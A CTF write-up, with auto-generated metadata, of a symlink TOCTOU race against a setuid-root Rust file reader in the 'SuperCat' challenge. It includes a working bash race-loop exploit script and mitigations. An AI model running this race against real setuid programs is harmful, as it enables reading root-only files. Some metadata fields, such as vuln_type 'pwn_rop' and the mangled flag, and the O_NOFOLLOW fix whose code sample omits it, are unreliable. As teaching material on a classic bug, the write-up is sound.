---
title: "SuperCat CTF Challenge Write-up"
contest: "GPN-CTF-2026"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "ncat --ssl wok-tossed-chocolate-over-minced-curry-dhpl.gpn24.ctf.kitctf.de 443 → ls -la → **Check (Time-of-Check)**: `std::fs::metadata(file)` - reads file metadata (owner, permissions) via `stat()` syscall"
key_payload: "CTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}"
one_liner: "SuperCat CTF Challenge Write-up"
lesson: "1. **TOCTOU is real** - even in \"safe\" languages like Rust, filesystem operations are not atomic
2. **Setuid + symlinks = danger** - classic combination for privilege escalation
3. **Rust's safety guarantees don't extend to filesystem races** - `std::fs` operations map directly to syscalls
4. **Always use file descriptors for atomic check-and-use** when permissions matter"
quality: "medium"
full_path: "GPN-CTF-2026-SuperCat CTF Challenge Write-up.full.md"
meta_path: "GPN-CTF-2026-SuperCat CTF Challenge Write-up.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SuperCat CTF Challenge Write-up"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 8
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/N4P1x/Writeups/blob/main/GPN-CTF-2026/misc/SuperCat.md"
wp_author: "N4P1x"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（N4P1x-Writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: N4P1x-Writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SuperCat CTF Challenge Write-up

# SuperCat CTF Challenge Write-up
**Author:** N4P1  
**Challenge:** SuperCat (Miscellaneous)  
**Host:** wok-tossed-chocolate-over-minced-curry-dhpl.gpn24.ctf.kitctf.de:443  
**Flag:** `GPNCTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}`

---

## Challenge Description

> SuperCat. DO NOT EAT. The better, newer, more tasteful version of cat. Obv. highly opinionated ncat --ssl wok-tossed-chocolate-over-minced-curry-dhpl.gpn24.ctf.kitctf.de 443

The challenge name "SuperCat" and the reference to `ncat --ssl` suggested this was a custom `cat` implementation with SSL connectivity to a remote server.

---

## Initial Reconnaissance

### Connecting to the Challenge

```bash
ncat --ssl wok-tossed-chocolate-over-minced-curry-dhpl.gpn24.ctf.kitctf.de 443
```

This dropped us into a shell as user `ctf` (UID 1000) on the challenge container.

### Environment Enumeration

```bash
# Check home directory
ls -la
# Total 16 - standard .bashrc, .profile, .bash_history

# Check for supercat binary
which supercat
# /usr/local/bin/supercat

# Check supercat permissions
ls -la /usr/local/bin/supercat
# -rwsr-xr-x. 1 root root 471224 Jun  5 09:18 /usr/local/bin/supercat
# ^ SETUID ROOT!

# Check for flag
ls -la /flag
# -r--------. 1 root root 36 Jun  5 09:33 /flag
# ^ Owned by root, mode 0400 (readable only by root)

# Check current user
id
# uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
```

Key findings:
- `supercat` is **setuid root** (`-rwsr-xr-x`)
- `/flag` is owned by root with permissions `0400` (only root can read)
- We are user `ctf` (UID 1000) with no special groups

---

## Source Code Analysis

The challenge provided the Rust source code at `/home/n4p1/supercat/main.rs` (also visible in the Dockerfile build context).

### Critical Code Sections

```rust
fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        println!("Usage: {} <file>", args[0]);
        std::process::exit(1);
    }
    let file = Path::new(&args[1]);
    let file_meta = std::fs::metadata(file).expect("could not get file info");
    // hail to unix
    let fs_mode = file_meta.permissions().mode();
    let user_perms = get_permissions();
    //same user
    if (user_perms.uid == file_meta.uid() && (fs_mode & 0o400) != 0) {
        grant_read(file);
    }
    if (user_perms.gid == file_meta.gid()) && (fs_mode & 0o040) != 0 {
        grant_read(file);
    }
    //check other groups
    if user_perms.groups.contains(&(file_meta.gid())) && (fs_mode & 0o040) != 0 {
        grant_read(file)
    }
    if (fs_mode & 0o004) != 0 {
        grant_read(file)
    }
    println!("this super cat wont be tricked by your pesky bribery attempts. Maybe next time try gourmet treats instead of  dog food");
}

fn grant_read(file: &Path) {
    let content = fs::read_to_string(file).expect("Could not read file as string");
    print!("{}", content);
}
```

### Vulnerability: TOCTOU (Time-of-Check to Time-of-Use)

The vulnerability is a classic **TOCTOU race condition**:

1. **Check (Time-of-Check)**: `std::fs::metadata(file)` - reads file metadata (owner, permissions) via `stat()` syscall
2. **Use (Time-of-Use)**: `fs::read_to_string(file)` - reads file content via `open()` + `read()` syscalls

**These are two separate syscalls with a gap between them!**

If we can change what `file` points to between the `metadata()` call and the `read_to_string()` call, we can bypass the permission checks.

### Why Symlinks Work

- `metadata()` follows symlinks by default (uses `stat()`, not `lstat()`)
- `read_to_string()` also follows symlinks
- If we swap a symlink target between the two calls:
  - `metadata()` sees our owned file (passes permission check)
  - `read_to_string()` reads the flag (because symlink now points to `/flag`)

Since `supercat` runs as **setuid root**, the `read_to_string()` call executes with root privileges and can read `/flag`.

---

## Exploitation

### Strategy: Symlink Race

1. Create a world-readable file we own (`/home/ctf/myfile`)
2. Create a symlink pointing to it (`/home/ctf/link -> /home/ctf/myfile`)
3. In a tight loop:
   - Point symlink to our file
   - Immediately point symlink to `/flag`
   - Run `supercat /home/ctf/link`
4. Win the race: `metadata()` sees our file, `read_to_string()` reads `/flag`

### Exploit Script

```bash
#!/bin/bash
# Create a file we own with world read
echo "test" > /home/ctf/myfile
chmod 644 /home/ctf/myfile

# Create symlink to our file
ln -sf /home/ctf/myfile /home/ctf/link

# Race loop
while true; do
    # Point to our file
    ln -sf /home/ctf/myfile /home/ctf/link
    # Immediately point to flag (background)
    ln -sf /flag /home/ctf/link &
    # Run supercat
    /usr/local/bin/supercat /home/ctf/link 2>/dev/null | \
        grep -v "this super cat wont be tricked" | \
        grep -v "test"
done
```

### Execution

```bash
chmod +x /home/ctf/race.sh
/home/ctf/race.sh
```

### Output

```
GPNCTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}
GPNCTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}
GPNCTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}
...
```

The flag appears repeatedly as we win the race multiple times.

---

## Root Cause Analysis

| Component | Behavior |
|-----------|----------|
| `std::fs::metadata()` | Calls `stat()` - follows symlinks, checks perms on target |
| `fs::read_to_string()` | Calls `open()` + `read()` - follows symlinks, reads target |
| **Gap** | Two separate syscalls, non-atomic |
| **Setuid** | Process runs as root during `read_to_string()` |

The permission check uses the **symlink target at time of `metadata()`**, but the read uses the **symlink target at time of `read_to_string()`**. These can differ.

---

## Mitigation (How to Fix)

1. **Use `open()` with `O_NOFOLLOW`** and `fstat()` on the file descriptor:
   ```rust
   let fd = File::open(file).unwrap();
   let meta = fd.metadata().unwrap(); // fstat on fd, no race
   // check perms on meta
   let mut content = String::new();
   fd.read_to_string(&mut content).unwrap();
   ```

2. **Or use `std::fs::File::open()` once and reuse the handle** for both metadata and reading.

3. **Avoid setuid binaries** - use capabilities (`CAP_DAC_OVERRIDE`) or sudo policies instead.

---

## Lessons Learned

1. **TOCTOU is real** - even in "safe" languages like Rust, filesystem operations are not atomic
2. **Setuid + symlinks = danger** - classic combination for privilege escalation
3. **Rust's safety guarantees don't extend to filesystem races** - `std::fs` operations map directly to syscalls
4. **Always use file descriptors for atomic check-and-use** when permissions matter

---

## Flag

```
GPNCTF{RU5t_i5_5hi7_CHAnGe_my_m1nD}
```

---

*Write-up by N4P1*